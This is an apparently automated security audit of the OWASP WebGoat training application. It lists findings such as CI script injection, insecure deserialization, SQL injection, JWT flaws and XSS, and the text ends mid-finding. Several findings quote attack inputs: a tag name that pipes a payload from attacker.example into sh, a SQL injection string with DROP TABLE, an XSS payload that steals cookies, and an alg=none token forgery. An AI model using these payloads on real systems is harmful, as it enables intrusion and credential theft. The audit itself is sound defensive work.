
## .github/workflows/build.yml



No vulnerabilities found.

## .github/workflows/release.yml



### [HIGH] GitHub Actions script injection via untrusted tag name
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
            mvn --no-transfer-progress install -DskipTests
```
- **Explanation**: The workflow interpolates `github.ref_name` directly into shell commands. Git tag names can contain shell metacharacters such as `;`, `&`, backticks, or `$()`, and the `v*` trigger does not restrict them. An attacker able to push a malicious tag (for example, `v;curl https://attacker.example/payload|sh`) can execute arbitrary commands on the runner before the release and Docker steps. The runner has access to `GITHUB_TOKEN` and Docker Hub credentials (`DOCKERHUB_TOKEN`), and the workflow can create releases and push Docker images, so the impact includes credential theft, repository modification, and poisoning published artifacts.

## Dockerfile



### [MEDIUM] Insecure Java runtime configuration: broad reflective access to JDK internals
- **File**: `Dockerfile:25`
- **CWE**: CWE-284
- **Evidence**:
```
    "--add-opens", "java.base/java.lang=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
    "--add-opens", "java.base/java.text=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.beans=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: The Dockerfile launches Java with broad `--add-opens` options that expose private JDK packages to all unnamed modules. This disables Java Platform Module System strong encapsulation and permits deep reflective access to internal classes and private members. If the application contains any reflection-, deserialization-, or expression-language-related weakness, an attacker can use these opened packages to bypass encapsulation restrictions and build exploit gadgets, increasing the likelihood of remote code execution.

## pom.xml



### [CRITICAL] Use of vulnerable dependency (unsafe deserialization)
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
      <xstream.version>1.4.5</xstream.version>
```
- **Explanation**: The POM pins `com.thoughtworks.xstream:xstream` to version 1.4.5 and includes it as a direct dependency. XStream 1.4.5 is vulnerable to unsafe deserialization of untrusted XML, allowing an attacker who can submit crafted XML to the application to trigger arbitrary code execution.

### [HIGH] Use of vulnerable dependency (JWT signature verification bypass)
- **File**: `pom.xml:80`
- **CWE**: CWE-347
- **Evidence**:
```
      <jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: The POM pins `io.jsonwebtoken:jjwt` to version 0.9.1 and includes it as a direct dependency. JJWT 0.9.1 is affected by a JWT signature verification bypass, allowing an attacker to craft a JWT that passes validation. If the application uses JJWT for authentication or authorization, this can lead to forged tokens and unauthorized access.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java



### [CRITICAL] Insecure Deserialization Leading to OS Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();

    // do something with the data
    log.info("restoring task: {}", taskName);
    log.info("restoring time: {}", requestedExecutionTime);

    if (requestedExecutionTime != null
        && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
            || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
      // do nothing is the time is not within 10 minutes after the object has been created
      log.debug(this.toString());
      throw new IllegalArgumentException("outdated");
    }

    // condition is here to prevent you from destroying the goat altogether
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
        BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line = null;
        while ((line = in.readLine()) != null) {
          log.info(line);
        }
      } catch (IOException e) {
        log.error("IO Exception", e);
      }
    }
  }
```
- **Explanation**: If the application deserializes attacker-controlled serialized data into this class, `readObject` executes during deserialization. `defaultReadObject()` restores attacker-controlled fields, and the time check is bypassed by setting `requestedExecutionTime` to a current time or `null`. The attacker-controlled `taskAction` is then passed to `Runtime.exec`, causing OS command execution (e.g., `sleep` DoS or `ping` outbound probes). This is exploitable without normal authentication/authorization if serialized objects are accepted from untrusted sources.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java



## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java



### [CRITICAL] Use of NoOpPasswordEncoder (Plaintext Passwords)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96`
- **CWE**: CWE-327
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: The application uses `NoOpPasswordEncoder`, meaning passwords are not hashed and are stored/verified as plaintext. If the user database or backups are exposed, attackers obtain usable credentials directly. This also removes salting and work-factor protections, enabling credential reuse and credential-stuffing attacks.

### [HIGH] Unauthenticated Actuator Endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-200
- **Evidence**:
```
                  auth.requestMatchers(
                          "/favicon.ico",
                          "/css/**",
                          "/images/**",
                          "/js/**",
                          "/fonts/**",
                          "/plugins/**",
                          "/proxy.pac",
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: All `/actuator/**` paths are permitted without authentication. If Spring Boot Actuator is present and management endpoints are exposed, anonymous users may access sensitive operational endpoints such as `env`, `beans`, `mappings`, `configprops`, `loggers`, `heapdump`, or `threaddump`. This can disclose secrets, internal configuration, and application internals, and may enable denial of service if endpoints such as `shutdown` are exposed.

### [HIGH] Global CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application while session-based authentication is used. An attacker can force an authenticated victim to submit state-changing requests, including administrative actions if an admin is logged in, login CSRF, or other authenticated mutations. This can lead to account takeover, privilege abuse, or unwanted application state changes.

### [MEDIUM] Security Headers Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security headers removes browser protections such as `X-Frame-Options`, `X-Content-Type-Options`, `Cache-Control`, and `Strict-Transport-Security`. This increases exposure to clickjacking, MIME-sniffing attacks, caching of sensitive authenticated responses, and downgrade attacks when HTTPS is used.

### [MEDIUM] Unauthenticated Mail Delivery Endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The `POST /mail` endpoint is accessible without authentication. An anonymous attacker can deliver messages to mailboxes, enabling phishing, spam, mailbox poisoning, or content injection. Even if mailbox reads are authenticated, unauthenticated write access to a user-facing messaging function is a broken access control weakness.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java



### [HIGH] Missing Authorization Allows Arbitrary Email Sending
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint accepts a full `Email` object from the request body and persists it without verifying the caller’s identity, restricting the recipient, or binding the message to the authenticated user. An attacker who can reach this endpoint can send arbitrary messages to any user’s mailbox, spoof sender fields, and pollute or manipulate mailbox state. Even if Spring Security requires authentication for the route, any authenticated user can still target other users.

### [HIGH] Missing Authorization Allows Deletion of All Mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The handler deletes all `Email` records without checking authentication, authorization, or ownership. Any caller able to invoke `DELETE /mail` can wipe the mailboxes of all users. If the route is protected only by login, any authenticated user can still destroy data for other users, causing loss of integrity and availability of the mailbox feature.

## src/main/java/org/owasp/webgoat/container/users/UserService.java



### [CRITICAL] SQL injection via unsanitized username in CREATE SCHEMA
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement. If the username can contain a double quote, an attacker can break out of the quoted identifier and inject additional SQL, for example a username like `x" authorization dba; DROP TABLE users; --`. Because `JdbcTemplate.execute()` sends the constructed string to the database, this can lead to arbitrary SQL execution with the application database user’s privileges, enabling data theft, data modification, or privilege escalation.

### [HIGH] Plaintext password storage / NoOpPasswordEncoder usage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
  /**
   * Resets the password of an existing user.
   *
   * @param username the username whose password should be reset
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
   * @throws UsernameNotFoundException when the user does not exist
   */
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The code explicitly states that passwords are stored as-is because `NoOpPasswordEncoder` is used. This means user passwords are persisted without hashing or salting. If the database, backups, logs, or entity serialization are exposed, attacker can recover valid credentials directly, leading to account takeover and potential lateral movement if users reuse passwords.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java



### [CRITICAL] Authentication Bypass via Ignored User ID and Optional Security Questions
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The `userId` parameter is ignored; verification always uses the hardcoded `verifyUserId`. Worse, the method only rejects wrong answers when `secQuestion0` or `secQuestion1` are present, but it does not require them to be present. An attacker can submit a map of size 2 with arbitrary keys and values (for example, `{"foo":"bar","baz":"qux"}`), and the method returns `true`. If callers treat this return value as proof that the requested account has been verified, an attacker can bypass account verification for any user ID and potentially take over accounts or skip security checks.

### [HIGH] Hardcoded Verification Credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:14`
- **CWE**: CWE-798
- **Evidence**:
```
// simulating database storage of verification credentials
private static final Integer verifyUserId = 1223445;
private static final Map<String, String> userSecQuestions = new HashMap<>();

static {
  userSecQuestions.put("secQuestion0", "Dr. Watson");
  userSecQuestions.put("secQuestion1", "Baker Street");
}
```
- **Explanation**: Verification credentials are embedded directly in application source code and used by the account verification logic. An attacker who obtains source code, configuration, or decompiled application artifacts can recover these values and use them to pass account verification. Even if the code is not deployed, this pattern exposes authentication secrets and makes credential rotation or per-user verification impossible.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java



### [CRITICAL] SQL Injection via concatenated user input in SQL query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
      try (var connection = dataSource.getConnection()) {
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
        ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The application builds the SQL query by concatenating attacker-controlled `username_login` and `password_login` values directly into the SQL string before passing it to `PreparedStatement`. Although `PreparedStatement` is used, no parameter placeholders (`?`) are used, so the SQL syntax remains controllable by the user. Because `username_login` must equal `Larry`, an attacker can still inject through `password_login`, for example with a value like `' OR '1'='1' --`, causing the query to return rows and bypass authentication. This can lead to authentication bypass and potentially unauthorized data access or further SQL injection-based data exfiltration.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



### [MEDIUM] Weak RSA public exponent in key generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-327
- **Evidence**:
```
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };

  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
    keyPairGenerator.initialize(kpgSpec);
    // keyPairGenerator.initialize(2048);
    return keyPairGenerator.generateKeyPair();
  }
```
- **Explanation**: `generateKeyPair()` randomly selects the RSA public exponent from `FERMAT_PRIMES`, which includes very small exponents (`3`, `5`, `17`, `257`). This means most generated keys use a weak public exponent instead of the recommended minimum of `65537`. Low public exponents can enable RSA attacks in contexts with textbook RSA or insufficient padding validation, and they violate cryptographic standards such as FIPS/NIST recommendations. Even when used with padded signatures, this weakens the security margin and may allow plaintext recovery or signature forgery under certain attack conditions.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java



### [HIGH] Use of broken MD5 hash for security-sensitive secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint exposes an MD5 hash of a secret. MD5 is cryptographically broken and extremely fast to compute, allowing attackers to use precomputed rainbow tables or brute-force attacks to recover the secret from the returned hash. If the secret is used for authentication, authorization, or integrity checks, this can lead to credential recovery and security bypass.

### [MEDIUM] Non-cryptographic random used to select secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not a cryptographically secure random number generator and is unsuitable for selecting security-sensitive secrets. Its output can be predictable under some conditions. For security-sensitive secret generation, `SecureRandom` should be used. In this code, the weakness is amplified by the small hardcoded secret space, making secret recovery trivial.

### [MEDIUM] Hardcoded secrets in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The possible secrets are embedded directly in source code. Anyone with access to the source code or decompiled bytecode can recover the valid secret values and bypass the hashing challenge without needing to crack the hash. If these values are reused elsewhere as real credentials, the impact is broader credential compromise.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java



## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java



### [CRITICAL] Unsafe Java Deserialization of User-Controlled Input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:43`
- **CWE**: CWE-502
- **Evidence**:
```
      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The endpoint accepts a user-supplied `token`, Base64-decodes it, and passes the bytes directly to `ObjectInputStream.readObject()` without any deserialization whitelist, `ObjectInputFilter`, or safe parser. The `instanceof VulnerableTaskHolder` check occurs only after deserialization has already been performed, so malicious objects can execute code during deserialization before the type check is reached. An attacker can supply a crafted serialized object that triggers a gadget chain present on the application classpath, potentially achieving remote code execution, arbitrary file access, or server compromise.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java



### [HIGH] Predictable session identifiers due to weak PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
  protected static final int MAX_SESSIONS = 50;

  private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are generated using `java.util.Random` and then become sequential (`++id`) combined with a timestamp. This is not cryptographically secure and makes session IDs predictable. If an attacker obtains one valid session ID, they can infer or brute-force nearby IDs by incrementing the numeric prefix and using the timestamp component. Because `authenticate()` trusts any ID found in `sessions` and marks the request as authenticated, this enables session hijacking and unauthorized access.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java



### [HIGH] Broken Access Control via User-Controlled Profile ID (IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```
    @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
    @ResponseBody
    public AttackResult completed(
        @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      // this is where it starts ... accepting the user submitted ID and assuming it will be the same
      // as the logged in userId and not checking for proper authorization
      // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
      // everyone, right?
      // Except that this is a vulnerable app ... so we will
      UserProfile currentUserProfile = new UserProfile(userId);
      if (userSubmittedProfile.getUserId() != null
          && !userSubmittedProfile.getUserId().equals(authUserId)) {
        // let's get this started ...
        currentUserProfile.setColor(userSubmittedProfile.getColor());
        currentUserProfile.setRole(userSubmittedProfile.getRole());
        // we will persist in the session object for now in case we want to refer back or use it later
        userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
        if (currentUserProfile.getRole() <= 1
            && currentUserProfile.getColor().equalsIgnoreCase("red")) {
          return success(this)
              .feedback("idor.edit.profile.success1")
              .output(currentUserProfile.profileToMap().toString())
              .build();
        }
```
- **Explanation**: The endpoint accepts a `userId` from the request path and a profile object from the request body, but it never verifies that the authenticated user is authorized to edit the profile identified by `userId`. It only compares the submitted profile’s `userId` with the authenticated user’s ID to decide whether the request is for “another” profile, then updates that profile’s `color` and `role` using attacker-controlled values. An attacker can issue a request such as `PUT /IDOR/profile/victimId` with a JSON body containing `{"userId":"victimId","color":"red","role":1}`; because `victimId` does not equal the authenticated user ID, the code applies the submitted values and returns success when the attacker-controlled `role <= 1` and `color == "red"`. This allows unauthorized modification of other users’ profiles and privilege/role manipulation without any authorization check.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java



### [HIGH] Broken access control (IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43`
- **CWE**: CWE-639
- **Evidence**:
```
  @GetMapping(
      path = "/IDOR/profile/{userId}",
      produces = {"application/json"})
  @ResponseBody
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
        } else {
          return failed(this).feedback("idor.view.profile.close1").build();
        }
      } else {
        return failed(this).feedback("idor.view.profile.close2").build();
      }
    }
    return failed(this).build();
  }
```
- **Explanation**: The endpoint accepts an arbitrary `userId` from the request path and returns `requestedProfile.profileToMap()` without verifying that the authenticated user (`tom`) is authorized to access that profile. The only checks are that the user is authenticated and that the requested ID is not the authenticated user's own ID. An attacker can therefore request another user's profile by supplying a valid victim ID and receive unauthorized profile data, enabling horizontal privilege escalation and user enumeration through differing responses.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java



### [CRITICAL] Hardcoded credentials and JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The application embeds both the login password and the HMAC signing key used for JWTs in source code. Anyone with access to the source, binary, or logs can authenticate as `Jerry` and forge valid HS512-signed JWTs with arbitrary claims, such as `user=Tom`, bypassing authentication and access controls. The 16-character ASCII secret is also weak for HS512.

### [HIGH] JWT signature verification bypass via alg=none
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```
    Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
    Claims claims = (Claims) jwt.getBody();
    String user = (String) claims.get("user");
    if ("Tom".equals(user)) {
      if ("none".equals(jwt.getHeader().get("alg"))) {
        return ok(success(this).feedback("jwt-refresh-alg-none").build());
      }
      return ok(success(this).build());
    }
```
- **Explanation**: The parser is not configured to enforce an expected signed algorithm, and the code explicitly accepts tokens whose header contains `alg=none` when the `user` claim is `Tom`. An attacker can send an unsigned JWT with `{"alg":"none"}` and `{"user":"Tom"}` to bypass signature verification and impersonate the target user.

### [HIGH] JWT access tokens issued without expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69`
- **CWE**: CWE-613
- **Evidence**:
```
    String token =
        Jwts.builder()
            .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
```
- **Explanation**: The JWT builder never sets an expiration time, so issued access tokens remain valid indefinitely. If a token is leaked, logged, or intercepted, the attacker retains persistent access with no natural expiry, increasing the impact of token compromise.

### [MEDIUM] Refresh token reuse due to non-atomic check-and-remove
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-367
- **Evidence**:
```
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
      } else {
```
- **Explanation**: `validRefreshTokens` is a shared `ArrayList`, and the `contains` check followed by `remove` is not atomic. An attacker can send concurrent `/JWT/refresh/newToken` requests using the same refresh token; multiple requests may pass the `contains` check before the token is removed, allowing the same refresh token to be reused and obtain multiple new token pairs.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java



### [CRITICAL] Hardcoded Weak JWT Signing Secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing key is derived from a hardcoded list of five low-entropy dictionary words and is used to sign and verify tokens. An attacker can obtain a valid token from `/JWT/secret/gettoken`, brute-force or directly test the five possible secrets, then forge a JWT containing all required claims with `username` set to `WebGoat`. This allows authentication/authorization bypass on the `/JWT/secret` endpoint.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java



### [CRITICAL] SQL injection in JWT signing key resolution
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
                          final String kid = (String) header.get("kid");
                          try (var connection = dataSource.getConnection()) {
                            ResultSet rs =
                                connection
                                    .createStatement()
                                    .executeQuery(
                                        "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The JWT `kid` header value is attacker-controlled and concatenated directly into a SQL query before signature verification occurs. An attacker can submit a crafted JWT with a malicious `kid` to execute arbitrary SQL through the `jwt_keys` lookup. This can be used to extract signing keys from the database, forge valid JWTs, and potentially read or manipulate other database contents.

### [MEDIUM] Information disclosure through SQL error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:88`
- **CWE**: CWE-209
- **Evidence**:
```
                          } catch (SQLException e) {
                            errorMessage[0] = e.getMessage();
                          }
                          return null;
                        }
                      })
                  .parseClaimsJws(token);
          if (errorMessage[0] != null) {
            return failed(this).output(errorMessage[0]).build();
          }
```
- **Explanation**: Raw SQL exception messages are returned to the client. This can reveal database structure, query syntax, and other internal details that assist an attacker in refining SQL injection payloads against the vulnerable `kid` parameter.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java



### [HIGH] Sensitive Credentials Written to Application Logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The application generates an admin password and immediately writes it to the application log. Anyone with access to application logs, log aggregation systems, backups, or log output channels can recover the Base64-encoded password, decode it, and authenticate as `Admin` through the `/LogSpoofing/log-bleeding` endpoint.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java



### [HIGH] Reflected XSS via unsanitized username output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
- **Evidence**:
```
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
```
- **Explanation**: The `username` request parameter is echoed back in the `output` field without HTML encoding. The code only replaces newlines with `<br/>` and rejects `<p>` or `<div>`, but it does not neutralize other HTML tags or event handlers. An attacker can submit a username such as `<img src=x onerror=alert(document.cookie)>admin`, which satisfies the success condition and is returned unescaped. If the WebGoat UI renders the assignment result as HTML, this allows reflected cross-site scripting, enabling cookie/session theft, phishing, or actions performed in the victim’s browser.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java



### [HIGH] Weak Password Hashing Using SHA-256 with Static Salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The code hashes passwords using a single iteration of SHA-256 with a static, predictable salt. This is not suitable for password storage or password-derived verification because SHA-256 is computationally cheap and the static salt enables precomputed or shared rainbow tables and highly optimized GPU cracking. If an attacker obtains the `userHash` value, they can brute-force it offline and recover the original password, leading to account takeover.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java



No vulnerabilities found.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java



### [MEDIUM] Missing Access Control on User Listing Endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java`:50
- **CWE**: CWE-862
- **Evidence**:
```
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
